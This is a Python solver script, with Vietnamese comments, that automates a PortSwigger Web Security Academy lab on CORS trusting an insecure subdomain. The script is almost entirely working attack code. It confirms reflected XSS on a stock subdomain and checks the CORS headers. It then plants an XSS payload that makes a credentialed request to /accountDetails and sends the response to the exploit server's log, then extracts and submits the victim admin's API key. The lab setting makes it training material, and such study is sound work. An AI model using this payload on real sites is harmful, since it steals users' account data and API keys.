# python cross_origin_resource_sharing_solution_3.py -t https://0ab300b303ad447d802e03250009002f.web-security-academy.net/ -u wiener -p peter -es https://exploit-0a59007903af445580c40223014500e1.exploit-server.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import time


class CrossOriginResourceSharingExploit:
    def __init__(self, target_url, username, password, exploit_server, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        self.exploit_server = exploit_server.rstrip('/')

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response

    def send_request_post(self, url, data=None, headers=None, follow_redirects=False):
        response = self.session.post(url=url, data=data, headers=headers, follow_redirects=follow_redirects)
        return response

    def action_payload_exploit_server(self, formAction, payload=None, follow_redirects=False):
        url = self.exploit_server

        data = {
            "urlIsHttps": "on",
            "responseFile": "/exploit",
            "responseHead": "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8",
            "responseBody": payload,
            "formAction": formAction,
        }

        respone = self.session.post(url=url, data=data, follow_redirects=follow_redirects)
        return respone

    def get_access_log(self):
        """Lấy Access Log từ Exploit Server"""
        log_url = f"{self.exploit_server}/log"
        res = self.session.get(log_url, follow_redirects=True)
        return res.text

    def check_solved(self, follow_redirects=True):
        res = self.session.get(f"{self.url}/", follow_redirects=follow_redirects)
        return "Congratulations, you solved the lab!" in res.text

    @staticmethod
    def extract_apikey(log_text):
        """
        1 regex duy nhất:
          1) apikey%22%3A%20%22KEY%22   (encode hoàn toàn)
          2) apikey%22:%20%22KEY%22     (dấu ':' không encode - log thực tế)
          3) "apikey": "KEY"            (JSON thô)
          4) apikey=KEY / apikey: KEY   (query thô)
        """
        m = re.search(
            r'apikey(?:%22|["\'])?\s*(?:%3A|:|=)\s*(?:%20|\+|\s)*(?:%22|["\'])?([a-zA-Z0-9]{16,})',
            log_text
        )
        return m.group(1) if m else None


def main():
    parser = argparse.ArgumentParser(description="Lab: CORS vulnerability with trusted insecure protocols")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("-es", "--exploit-server", required=True, help="Exploit server URL (e.g. http://exploit-xxx.exploit-server.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = CrossOriginResourceSharingExploit(
        args.target,
        args.username,
        args.password,
        args.exploit_server,
        args.proxy
    )

    # STEP 1: Login
    print("\n[*] STEP 1: Login")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # STEP 2: Xác định subdomain stock
    print("\n[*] STEP 2: Xác định subdomain stock từ chức năng Check stock")
    domain = exploit_bot.url.replace('https://', '').split('/')[0]
    stock_subdomain = f"stock.{domain}"
    stock_url = f"http://{stock_subdomain}"
    print(f"[+] Stock subdomain: {stock_url}")

    # STEP 3: Kiểm tra XSS trên subdomain stock
    print("\n[*] STEP 3: Kiểm tra XSS trên subdomain stock")
    xss_test_url = f"{stock_url}/?productId=<script>alert(1)</script>&storeId=1"
    res_xss = exploit_bot.send_request_get(xss_test_url, follow_redirects=False)

    xss_body = res_xss.text
    xss_location = urllib.parse.unquote(res_xss.headers.get("Location", ""))
    reflected = ("<script>alert(1)</script>" in xss_body) or ("<script>alert(1)</script>" in xss_location)

    if reflected:
        print("[+] XSS reflected on stock subdomain (confirmed).")
    else:
        print("[-] XSS not confirmed in body/Location. Trying img onerror...")
        xss_test_url = f"{stock_url}/?productId=<img src=x onerror=alert(1)>&storeId=1"
        res_xss = exploit_bot.send_request_get(xss_test_url, follow_redirects=False)
        xss_body = res_xss.text
        xss_location = urllib.parse.unquote(res_xss.headers.get("Location", ""))
        reflected = ("onerror" in xss_body) or ("onerror" in xss_location)
        if reflected:
            print("[+] XSS reflected with img onerror (confirmed).")
        else:
            print("[-] Cannot confirm XSS. Lab may not be vulnerable.")
            return

    # STEP 4: Kiểm tra CORS với subdomain stock
    print("\n[*] STEP 4: Kiểm tra CORS với subdomain stock")
    res_cors = exploit_bot.send_request_get(
        f"{exploit_bot.url}/accountDetails",
        headers={"Origin": f"http://{stock_subdomain}"},
        follow_redirects=False
    )

    acao = res_cors.headers.get("Access-Control-Allow-Origin")
    acac = res_cors.headers.get("Access-Control-Allow-Credentials")

    print(f"[*] Access-Control-Allow-Origin: {acao}")
    print(f"[*] Access-Control-Allow-Credentials: {acac}")

    if acao != f"http://{stock_subdomain}" or acac != "true":
        print("[-] Server không whitelist subdomain stock hoặc không cho phép credentials.")
        return

    print("[+] Lỗ hổng CORS tồn tại: Server whitelist subdomain stock và cho phép credentials!")

    # STEP 5: Tạo payload XSS + CORS (iframe race condition)
    print("\n[*] STEP 5: Tạo payload khai thác")
    exploit_origin = exploit_bot.exploit_server
    target_origin = exploit_bot.url

    payload = f'''<script>
    var xss = "http://{stock_subdomain}/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','{target_origin}/accountDetails',true); req.withCredentials = true;req.send();function reqListener() {{location='{exploit_origin}/log?key='%2bthis.responseText; }};%3c/script>&storeId=1";
    if (window == top && location.search == '?race') {{
        var f = document.createElement('iframe');
        f.src = '/exploit?a';
        document.documentElement.appendChild(f);
        onload = function() {{
            setTimeout(function() {{
                f.onload = function() {{
                    f.onload = null;
                    location = xss;
                    f.contentWindow.history.back();
                }};
                f.contentWindow.location = '/exploit?b';
            }}, 50);
        }};
    }} else if (window == top) {{
        var w = window.open(xss);
        setTimeout(function() {{ w.location = '/exploit?race'; }}, 3000);
    }}
</script>'''

    print(f"[+] Payload:\n{payload}")

    exploit_bot.action_payload_exploit_server(payload=payload, formAction="STORE", follow_redirects=True)
    print("[+] Payload stored successfully.")

    # STEP 6: Gửi payload đến victim
    print("\n[*] STEP 6: Gửi payload đến victim (admin)")
    exploit_bot.action_payload_exploit_server(payload=payload, formAction="DELIVER_TO_VICTIM", follow_redirects=True)
    print("[+] Payload delivered to victim.")

    # STEP 7: Chờ victim truy cập và lấy Access Log (giống code base cũ: sleep 3s, không poll)
    print("\n[*] STEP 7: Chờ victim truy cập và lấy Access Log...")
    time.sleep(3)

    log_text = exploit_bot.get_access_log()
    print(f"[+] Access Log (500 ký tự đầu):\n{log_text[:500]}...")

    apikey = exploit_bot.extract_apikey(log_text)
    if not apikey:
        print("[-] Không tìm thấy API key trong log.")
        print("[*] Có thể victim chưa truy cập hoặc payload thất bại.")
        print(f"[*] Hãy kiểm tra thủ công tại: {exploit_bot.exploit_server}/log")
        return

    print(f"[+] API key của admin: {apikey}")

    # STEP 8: Submit API key
    print("\n[*] STEP 8: Submit API key để hoàn thành lab")
    submit_url = f"{exploit_bot.url}/submitSolution"
    data = {"answer": apikey}
    res_submit = exploit_bot.send_request_post(submit_url, data=data, follow_redirects=True)

    print(f"[+] Submit response: {res_submit.status_code}")
    if '"correct":true' in res_submit.text or exploit_bot.check_solved():
        print("[+] Solved lab!")
    else:
        print("[-] Failed to solve lab.")
        print(f"[DEBUG] Response: {res_submit.text}")


if __name__ == "__main__":
    main()